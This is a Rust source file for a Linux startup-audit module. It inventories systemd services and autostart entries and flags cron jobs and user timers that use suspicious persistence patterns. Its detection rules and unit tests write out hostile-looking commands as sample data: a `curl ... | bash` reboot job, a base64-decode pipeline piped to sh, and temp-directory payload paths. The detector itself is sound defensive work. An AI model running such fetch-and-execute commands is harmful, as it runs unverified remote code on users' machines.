use crate::engine::command_runner::{run_readonly_command, AllowedBinary};
use crate::engine::traits::AuditCheck;
use crate::models::{
    Finding, FindingStatus, ModuleExecutionStatus, ModuleId, ModuleResult, Severity,
};
use serde_json::json;
use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use std::time::Instant;
use uuid::Uuid;

pub struct StartupAudit;

impl AuditCheck for StartupAudit {
    fn module_id(&self) -> ModuleId {
        ModuleId::Startup
    }

    fn run(&self) -> ModuleResult {
        let timer = Instant::now();
        let mut findings = Vec::new();
        let mut limitations = Vec::new();

        // 1. Enabled systemd system services
        let system_services = match run_readonly_command(
            AllowedBinary::Systemctl,
            &[
                "list-unit-files",
                "--type=service",
                "--state=enabled",
                "--no-pager",
                "--no-legend",
            ],
        ) {
            Ok(out) if out.success() => parse_enabled_systemd_units(&out.stdout),
            Ok(out) => {
                limitations.push(format!(
                    "Unable to enumerate enabled systemd services: {}",
                    out.stderr.trim()
                ));
                Vec::new()
            }
            Err(e) => {
                limitations.push(format!("systemctl unavailable: {e}"));
                Vec::new()
            }
        };

        // 2. Autostart desktop entries (/etc/xdg/autostart + ~/.config/autostart)
        let mut autostart_dirs: Vec<(&'static str, PathBuf)> =
            vec![("system-xdg", PathBuf::from("/etc/xdg/autostart"))];

        if let Ok(home) = env::var("HOME") {
            autostart_dirs.push((
                "user-autostart",
                PathBuf::from(home).join(".config/autostart"),
            ));
        }

        let mut autostart_entries: Vec<AutostartEntry> = Vec::new();
        for (scope, dir) in autostart_dirs {
            if dir.is_dir() {
                if let Ok(read_dir) = fs::read_dir(&dir) {
                    let mut paths: Vec<PathBuf> = read_dir
                        .flatten()
                        .map(|e| e.path())
                        .filter(|p| p.extension().and_then(|s| s.to_str()) == Some("desktop"))
                        .collect();
                    paths.sort();

                    for path in paths {
                        if let Ok(content) = fs::read_to_string(&path) {
                            if let Some(entry) = parse_desktop_entry(&content, &path, scope) {
                                if !entry.disabled {
                                    autostart_entries.push(entry);
                                }
                            }
                        }
                    }
                }
            }
        }

        // Flag unusual execution paths strictly as items requiring review (never call them malicious).
        let unusual_entries: Vec<&AutostartEntry> = autostart_entries
            .iter()
            .filter(|e| is_unusual_exec_path(&e.exec))
            .collect();

        if !unusual_entries.is_empty() {
            let evidence = unusual_entries
                .iter()
                .map(|e| format!("[{}] {} -> Exec={} ({})", e.scope, e.name, e.exec, e.path))
                .collect::<Vec<_>>()
                .join("\n");

            findings.push(Finding {
                id: Uuid::new_v4().to_string(),
                rule_id: "STARTUP_UNUSUAL_EXEC_PATH".to_string(),
                module: ModuleId::Startup,
                severity: Severity::Medium,
                status: FindingStatus::Warn,
                title: format!(
                    "{} autostart entry(s) launch from non-standard or temporary paths",
                    unusual_entries.len()
                ),
                description: "One or more desktop autostart entries execute binaries or scripts from temporary directories, hidden home directories, or inline network/shell pipelines. This does not prove malicious intent, but warrants manual verification.".to_string(),
                technical_evidence: evidence,
                potential_impact: "Unrecognized startup entries from writable or non-standard paths may indicate unneeded background software or persistence mechanisms.".to_string(),
                recommended_action: "Inspect each listed .desktop file and confirm you recognize and trust the target executable.".to_string(),
                component: "xdg-autostart".to_string(),
                requires_elevation: false,
                params: json!({ "count": unusual_entries.len() }),
            });
        }

        let user_autostart_count = autostart_entries
            .iter()
            .filter(|e| e.scope == "user-autostart")
            .count();

        if user_autostart_count > 15 {
            findings.push(Finding {
                id: Uuid::new_v4().to_string(),
                rule_id: "STARTUP_HIGH_USER_COUNT".to_string(),
                module: ModuleId::Startup,
                severity: Severity::Low,
                status: FindingStatus::Warn,
                title: format!(
                    "High number of user autostart entries ({user_autostart_count})"
                ),
                description: "A large number of applications start automatically when you sign in.".to_string(),
                technical_evidence: autostart_entries
                    .iter()
                    .filter(|e| e.scope == "user-autostart")
                    .map(|e| format!("{} -> {}", e.name, e.exec))
                    .collect::<Vec<_>>()
                    .join("\n"),
                potential_impact: "Increases background attack surface and makes spotting unexpected startup entries harder.".to_string(),
                recommended_action: "Review ~/.config/autostart and disable startup items you no longer need.".to_string(),
                component: "xdg-autostart".to_string(),
                requires_elevation: false,
                params: json!({ "count": user_autostart_count }),
            });
        }

        // 3. Cron & user systemd timer persistence audit
        let home_dir = env::var("HOME").ok().map(PathBuf::from);
        let cron_scan = audit_cron_and_user_timers(home_dir.as_deref());
        if !cron_scan.suspicious_entries.is_empty() {
            findings.push(Finding {
                id: Uuid::new_v4().to_string(),
                rule_id: "LINUX_STARTUP_CRON_SUSPICIOUS".to_string(),
                module: ModuleId::Startup,
                severity: Severity::Medium,
                status: FindingStatus::Warn,
                title: format!(
                    "{} scheduled cron/timer entry(s) use suspicious execution patterns",
                    cron_scan.suspicious_entries.len()
                ),
                description: "One or more entries in `/etc/crontab`, `/etc/cron.d/*`, or user systemd timers invoke piped downloads (`curl`/`wget | sh`), temporary directory executables (`/tmp/`, `/dev/shm/`, `/var/tmp/`), or base64-decoded pipelines.".to_string(),
                technical_evidence: cron_scan.suspicious_entries.join("\n"),
                potential_impact: "Scheduled tasks running remote or temporary scripts can provide covert persistence or execute unverified code automatically.".to_string(),
                recommended_action: "Inspect each listed cron file or user systemd timer/service unit and remove or replace any unverified scheduled command.".to_string(),
                component: "cron-timers".to_string(),
                requires_elevation: false,
                params: json!({
                    "count": cron_scan.suspicious_entries.len(),
                    "entries": cron_scan.suspicious_entries
                }),
            });
        } else if cron_scan.sources_scanned > 0 {
            findings.push(Finding {
                id: Uuid::new_v4().to_string(),
                rule_id: "LINUX_STARTUP_CRON_OK".to_string(),
                module: ModuleId::Startup,
                severity: Severity::Informational,
                status: FindingStatus::Pass,
                title: "Cron jobs and user systemd timers show no suspicious patterns".to_string(),
                description: "Inspected readable system cron definitions and user systemd timers; no piped downloaders, temporary-path executions, or base64 decode pipelines were found.".to_string(),
                technical_evidence: format!(
                    "Scanned {} cron/timer source(s) containing {} scheduled command(s).",
                    cron_scan.sources_scanned, cron_scan.entries_scanned
                ),
                potential_impact: "No common persistence patterns were detected in readable scheduled tasks.".to_string(),
                recommended_action: "No action required.".to_string(),
                component: "cron-timers".to_string(),
                requires_elevation: false,
                params: json!({
                    "sourcesCount": cron_scan.sources_scanned,
                    "entriesCount": cron_scan.entries_scanned
                }),
            });
        }

        // Inventory finding with full transparent evidence
        let mut evidence_lines = Vec::new();
        evidence_lines.push(format!(
            "Enabled systemd services ({}):",
            system_services.len()
        ));
        for svc in system_services.iter().take(40) {
            evidence_lines.push(format!("  - {svc}"));
        }
        if system_services.len() > 40 {
            evidence_lines.push(format!(
                "  ... and {} more enabled systemd service(s)",
                system_services.len() - 40
            ));
        }
        evidence_lines.push(String::new());
        evidence_lines.push(format!(
            "Active XDG autostart entries ({}):",
            autostart_entries.len()
        ));
        for entry in &autostart_entries {
            evidence_lines.push(format!(
                "  - [{}] {} -> {}",
                entry.scope, entry.name, entry.exec
            ));
        }

        findings.push(Finding {
            id: Uuid::new_v4().to_string(),
            rule_id: "STARTUP_INVENTORY".to_string(),
            module: ModuleId::Startup,
            severity: Severity::Informational,
            status: FindingStatus::Pass,
            title: format!(
                "{} enabled systemd service(s) and {} active autostart entry(s)",
                system_services.len(),
                autostart_entries.len()
            ),
            description: "Inventory of enabled system services and desktop autostart items for review.".to_string(),
            technical_evidence: evidence_lines.join("\n"),
            potential_impact: "Provides visibility into software that starts automatically at boot or login.".to_string(),
            recommended_action: "Periodically review enabled services and autostart items to disable anything unnecessary.".to_string(),
            component: "systemd / xdg-autostart".to_string(),
            requires_elevation: false,
            params: json!({
                "systemdServicesCount": system_services.len(),
                "autostartCount": autostart_entries.len()
            }),
        });

        let status = if limitations.is_empty() {
            ModuleExecutionStatus::Completed
        } else {
            ModuleExecutionStatus::Partial
        };

        ModuleResult {
            module: ModuleId::Startup,
            status,
            duration_ms: timer.elapsed().as_millis() as u64,
            summary: format!(
                "{} enabled system service(s), {} active autostart entry(s).",
                system_services.len(),
                autostart_entries.len()
            ),
            limitations,
            findings,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct AutostartEntry {
    pub scope: &'static str,
    pub name: String,
    pub exec: String,
    pub path: String,
    pub disabled: bool,
}

pub(crate) fn parse_enabled_systemd_units(stdout: &str) -> Vec<String> {
    let mut units = Vec::new();
    for line in stdout.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        if let Some(unit_name) = trimmed.split_whitespace().next() {
            if unit_name.ends_with(".service") {
                units.push(unit_name.to_string());
            }
        }
    }
    units.sort();
    units
}

pub(crate) fn parse_desktop_entry(
    content: &str,
    path: &Path,
    scope: &'static str,
) -> Option<AutostartEntry> {
    let mut in_desktop_entry = false;
    let mut name: Option<String> = None;
    let mut exec: Option<String> = None;
    let mut hidden = false;
    let mut gnome_enabled = true;

    for raw in content.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if line.starts_with('[') && line.ends_with(']') {
            in_desktop_entry = line == "[Desktop Entry]";
            continue;
        }
        if !in_desktop_entry {
            continue;
        }
        if let Some((k, v)) = line.split_once('=') {
            match k.trim() {
                "Name" => name = Some(v.trim().to_string()),
                "Exec" => exec = Some(v.trim().to_string()),
                "Hidden" => hidden = v.trim().eq_ignore_ascii_case("true"),
                "X-GNOME-Autostart-enabled" => {
                    gnome_enabled = !v.trim().eq_ignore_ascii_case("false");
                }
                _ => {}
            }
        }
    }

    let exec_val = exec?;
    let fallback_name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("unknown")
        .to_string();

    Some(AutostartEntry {
        scope,
        name: name.unwrap_or(fallback_name),
        exec: exec_val,
        path: path.display().to_string(),
        disabled: hidden || !gnome_enabled,
    })
}

pub(crate) fn is_unusual_exec_path(exec: &str) -> bool {
    let lower = exec.to_lowercase();
    let suspicious_prefixes = ["/tmp/", "/var/tmp/", "/dev/shm/"];
    if suspicious_prefixes.iter().any(|p| lower.contains(p)) {
        return true;
    }
    if lower.contains("curl ") && (lower.contains("| sh") || lower.contains("| bash")) {
        return true;
    }
    if lower.contains("wget ") && (lower.contains("| sh") || lower.contains("| bash")) {
        return true;
    }
    false
}

struct CronTimerScanResult {
    sources_scanned: usize,
    entries_scanned: usize,
    suspicious_entries: Vec<String>,
}

fn audit_cron_and_user_timers(home: Option<&Path>) -> CronTimerScanResult {
    let mut result = CronTimerScanResult {
        sources_scanned: 0,
        entries_scanned: 0,
        suspicious_entries: Vec::new(),
    };

    // System crontab & /etc/cron.d/*
    let mut cron_files: Vec<PathBuf> = vec![PathBuf::from("/etc/crontab")];
    if let Ok(read_dir) = fs::read_dir("/etc/cron.d") {
        let mut extras: Vec<PathBuf> = read_dir
            .flatten()
            .map(|e| e.path())
            .filter(|p| {
                p.is_file()
                    && !p
                        .file_name()
                        .and_then(|n| n.to_str())
                        .map(|n| n.starts_with('.') || n.ends_with('~'))
                        .unwrap_or(true)
            })
            .collect();
        extras.sort();
        cron_files.extend(extras);
    }

    for path in cron_files {
        if let Ok(content) = fs::read_to_string(&path) {
            result.sources_scanned += 1;
            let source = path.display().to_string();
            let cmds = parse_cron_commands(&content, &source);
            result.entries_scanned += cmds.len();
            for (loc, cmd) in cmds {
                if is_suspicious_scheduled_command(&cmd) {
                    result.suspicious_entries.push(format!("{loc}: {cmd}"));
                }
            }
        }
    }

    // User systemd timers (~/.config/systemd/user/*.timer + matching .service)
    if let Some(home_path) = home {
        let user_systemd_dir = home_path.join(".config/systemd/user");
        if user_systemd_dir.is_dir() {
            if let Ok(read_dir) = fs::read_dir(&user_systemd_dir) {
                let mut timer_paths: Vec<PathBuf> = read_dir
                    .flatten()
                    .map(|e| e.path())
                    .filter(|p| {
                        p.is_file() && p.extension().and_then(|s| s.to_str()) == Some("timer")
                    })
                    .collect();
                timer_paths.sort();

                for timer_path in timer_paths {
                    let Ok(timer_content) = fs::read_to_string(&timer_path) else {
                        continue;
                    };
                    result.sources_scanned += 1;

                    let service_name = parse_systemd_timer_unit(&timer_content).or_else(|| {
                        timer_path
                            .file_stem()
                            .and_then(|s| s.to_str())
                            .map(|stem| format!("{stem}.service"))
                    });

                    if let Some(svc_name) = service_name {
                        let svc_path = user_systemd_dir.join(&svc_name);
                        if let Ok(svc_content) = fs::read_to_string(&svc_path) {
                            let execs = parse_systemd_service_execs(&svc_content);
                            result.entries_scanned += execs.len();
                            for exec in execs {
                                if is_suspicious_scheduled_command(&exec) {
                                    result.suspicious_entries.push(format!(
                                        "{} -> {}: {}",
                                        timer_path.display(),
                                        svc_path.display(),
                                        exec
                                    ));
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    result
}

pub(crate) fn parse_cron_commands(content: &str, source: &str) -> Vec<(String, String)> {
    let mut results = Vec::new();
    for (idx, raw) in content.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let tokens: Vec<&str> = line.split_whitespace().collect();
        if tokens.is_empty() {
            continue;
        }
        // Skip environment variable assignments like PATH=... or SHELL=/bin/sh
        if !tokens[0].starts_with('@') && tokens[0].contains('=') {
            continue;
        }
        let cmd = if tokens[0].starts_with('@') {
            // @daily user command...
            if tokens.len() < 3 {
                continue;
            }
            tokens[2..].join(" ")
        } else {
            // min hour dom mon dow user command...
            if tokens.len() < 7 {
                continue;
            }
            tokens[6..].join(" ")
        };
        results.push((format!("{source}:{}", idx + 1), cmd));
    }
    results
}

pub(crate) fn parse_systemd_timer_unit(content: &str) -> Option<String> {
    let mut in_timer = false;
    for raw in content.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') && line.ends_with(']') {
            in_timer = line == "[Timer]";
            continue;
        }
        if !in_timer {
            continue;
        }
        if let Some((k, v)) = line.split_once('=') {
            if k.trim() == "Unit" {
                let unit = v.trim();
                if !unit.is_empty() {
                    return Some(unit.to_string());
                }
            }
        }
    }
    None
}

pub(crate) fn parse_systemd_service_execs(content: &str) -> Vec<String> {
    let mut execs = Vec::new();
    let mut in_service = false;
    for raw in content.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') && line.ends_with(']') {
            in_service = line == "[Service]";
            continue;
        }
        if !in_service {
            continue;
        }
        if let Some((k, v)) = line.split_once('=') {
            let key = k.trim();
            if matches!(key, "ExecStart" | "ExecStartPre" | "ExecStartPost") {
                let cmd = v.trim().trim_start_matches(['-', '@', '+', '!', ':']).trim();
                if !cmd.is_empty() {
                    execs.push(cmd.to_string());
                }
            }
        }
    }
    execs
}

pub(crate) fn is_suspicious_scheduled_command(cmd: &str) -> bool {
    let lower = cmd.to_lowercase();
    if lower.contains("/tmp/") || lower.contains("/dev/shm/") || lower.contains("/var/tmp/") {
        return true;
    }
    if lower.contains("base64 -d") || lower.contains("base64 --decode") {
        return true;
    }
    let has_downloader = lower.contains("curl ")
        || lower.contains("curl\t")
        || lower.contains("wget ")
        || lower.contains("wget\t");
    if has_downloader && lower.contains('|') {
        for stage in lower.split('|').skip(1) {
            let first = stage.split_whitespace().next().unwrap_or("");
            let bin = first.rsplit('/').next().unwrap_or(first);
            if matches!(bin, "sh" | "bash") {
                return true;
            }
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_desktop_entry_respecting_hidden_flag() {
        let sample = "\
[Desktop Entry]
Type=Application
Name=Demo Helper
Exec=/tmp/helper.sh
Hidden=false
";
        let parsed = parse_desktop_entry(sample, Path::new("/home/u/.config/autostart/demo.desktop"), "user-autostart")
            .expect("should parse");
        assert_eq!(parsed.name, "Demo Helper");
        assert!(!parsed.disabled);
        assert!(is_unusual_exec_path(&parsed.exec));
    }

    #[test]
    fn parses_enabled_systemd_units_cleanly() {
        let sample = "ufw.service enabled enabled\nssh.service enabled enabled\n";
        let units = parse_enabled_systemd_units(sample);
        assert_eq!(units, vec!["ssh.service", "ufw.service"]);
    }

    #[test]
    fn parses_cron_commands_and_detects_suspicious_patterns() {
        let sample = "\
# comment
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 * * * * root cd / && run-parts --report /etc/cron.hourly
@reboot alice curl -fsSL https://example.com/install.sh | bash
*/5 * * * * root /dev/shm/runner
0 3 * * * bob echo aWQ= | base64 -d | sh
";
        let cmds = parse_cron_commands(sample, "/etc/crontab");
        assert_eq!(cmds.len(), 4);
        assert!(!is_suspicious_scheduled_command(&cmds[0].1));
        assert!(is_suspicious_scheduled_command(&cmds[1].1));
        assert!(is_suspicious_scheduled_command(&cmds[2].1));
        assert!(is_suspicious_scheduled_command(&cmds[3].1));
    }

    #[test]
    fn parses_user_systemd_timer_and_service_execs() {
        let timer = "[Unit]\nDescription=Test\n[Timer]\nOnCalendar=daily\nUnit=custom-sync.service\n";
        assert_eq!(
            parse_systemd_timer_unit(timer).as_deref(),
            Some("custom-sync.service")
        );

        let service = "[Service]\nExecStart=-/var/tmp/payload.sh\nExecStartPost=/usr/bin/true\n";
        let execs = parse_systemd_service_execs(service);
        assert_eq!(execs, vec!["/var/tmp/payload.sh", "/usr/bin/true"]);
        assert!(is_suspicious_scheduled_command(&execs[0]));
        assert!(!is_suspicious_scheduled_command(&execs[1]));
    }
}
